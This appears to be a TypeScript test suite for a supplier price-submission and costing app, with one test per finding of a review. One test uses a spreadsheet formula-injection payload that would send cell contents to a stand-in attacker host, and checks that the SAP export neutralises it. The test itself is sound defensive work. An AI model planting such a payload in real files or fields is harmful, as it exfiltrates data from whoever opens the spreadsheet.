// One test per finding of the final review of Scenario 2 (2026-12-07).
import { randomUUID } from 'node:crypto'
import { readFileSync } from 'node:fs'
import { beforeEach, describe, expect, it } from '../src/test-kit.ts'
import type { DatabaseSync } from 'node:sqlite'
import { explainProduct, type Model } from '../src/server/ai/explain.ts'
import { compareProduct } from '../src/server/costing/compare.ts'
import { createUser } from '../src/server/services/accounts.ts'
import { createSubmission, decide, exportApproved, WorkflowError } from '../src/server/services/submissions.ts'
import { all, asSupplier, importedDb, tempDir } from './helpers.ts'
import type { SubmissionInput } from '../src/shared/schemas.ts'

let db: DatabaseSync
let bintang: { id: number, supplierCode: string }
let manager: { id: number }
let buyer: { id: number }
const settings = { apiKey: 'sk-test-0000', model: 'gpt-6-luna', baseUrl: '', dailyCapUsd: '1', perUserPerHour: 100 }
const submit = (over: Partial<SubmissionInput>) => createSubmission(db, bintang, { material: '100018', price: '12.40', currency: 'MYR',
  per: '1', effectiveDate: '2027-01-01', reason: 'Stainless coil price increase', idempotencyKey: randomUUID(), ...over }, 'r')

beforeEach(async () => {
  db = await importedDb()
  bintang = asSupplier(await createUser(db, null, { email: 'b@x.test', name: 'B', role: 'supplier', supplierCode: '100003', password: 'correct horse 1' }))
  manager = await createUser(db, null, { email: 'm@x.test', name: 'M', role: 'item_manager', password: 'correct horse 2' })
  buyer = await createUser(db, null, { email: 'p@x.test', name: 'P', role: 'procurement', password: 'correct horse 3' })
})

describe('final review fixes', () => {
  it('1: compares a new price with the old one in the same unit when "per" changes', () => {
    const cond = all<{ material: string, price: string, per: string }>(db,
      "SELECT material, price, per FROM conditions WHERE vendor = '100003' AND per = '100' ORDER BY valid_from DESC")[0]!
    const oldUnit = Number(cond.price) / 100
    const s = submit({ material: cond.material, price: (oldUnit * 1.044).toFixed(2), per: '1', reason: 'Brass price increase from the mill' })
    expect(Number(s.changePct)).toBeGreaterThan(0)
    decide(db, manager.id, s.id, { approve: true }, 'r')
    const products = all<{ product: string }>(db, 'SELECT DISTINCT product FROM costed_lines WHERE material = ?', cond.material)
    const cmp = compareProduct(db, products[0]!.product, { at: '2027-01-01', includePending: false })
    const reason = cmp.items.flatMap(i => i.reasons).find(r => r.submissionId === s.id)!
    expect(reason.direction).toBe('up')
    expect(reason.quality).toBe('usable')
  })

  it('2: refuses a price SAP cannot hold (more than 2 decimals)', () => {
    expect(() => submit({ price: '12.4449' })).toThrow(/per 100|per 1000/)
    expect(() => submit({ price: '1244.49', per: '100' })).not.toThrow()
  })

  it('3: neutralises formulas and separators in the SAP export', () => {
    const s = submit({ reason: '=HYPERLINK("http://evil.example/?"&A1,"open")' })
    decide(db, manager.id, s.id, { approve: true }, 'r')
    const text = readFileSync(exportApproved(db, manager.id, tempDir(), 'r').path, 'utf8')
    expect(text).not.toMatch(/;=HYPERLINK/)
    expect(text).toMatch(/;'=HYPERLINK/)
  })

  it('7: flags a currency switch, comparing in MYR', () => {
    const s = submit({ price: '11.52', currency: 'USD' })
    expect(s.flaggedLarge).toBe(true)
    expect(Number(s.changePct)).toBeGreaterThan(100)
  })

  it('6: a dotted date in a usable reason does not disable the AI', async () => {
    const s = submit({ reason: 'New steel contract effective 01.01.2027' })
    decide(db, manager.id, s.id, { approve: true }, 'r')
    const cmp = compareProduct(db, '200004', { at: '2027-01-01', includePending: false })
    const model: Model = { async complete(_system, user) {
      const payload = JSON.parse(user.split('<data>')[1]!.split('</data>')[0]!.replace(/\\u003c/g, '<'))
      const r = payload.reasons.find((x: { text: string }) => x.text.includes('01.01.2027'))
      return { text: JSON.stringify({ themes: [{ theme: 'raw_material', summary: `Steel: "${r.text}".`, evidence: [r.id] }], unexplained: [], caveats: [] }), inputTokens: 1, outputTokens: 1 }
    } }
    const answer = await explainProduct(db, buyer.id, cmp, settings, model)
    expect(answer.writtenBy).toBe('ai')
  })

  it('5: gives up on a hanging AI within the overall deadline', async () => {
    const cmp = compareProduct(db, '200004', { at: '2026-12-01', includePending: false })
    const hang: Model = { complete: () => new Promise(() => {}) }
    const started = Date.now()
    const answer = await explainProduct(db, buyer.id, cmp, { ...settings, totalTimeoutMs: 1500 }, hang)
    expect(answer.writtenBy).toBe('fallback')
    expect(Date.now() - started).toBeLessThan(4000)
  })

  it('refuses an impossible date', () => {
    expect(() => submit({ effectiveDate: '2027-02-31' })).toThrow(WorkflowError)
  })
})
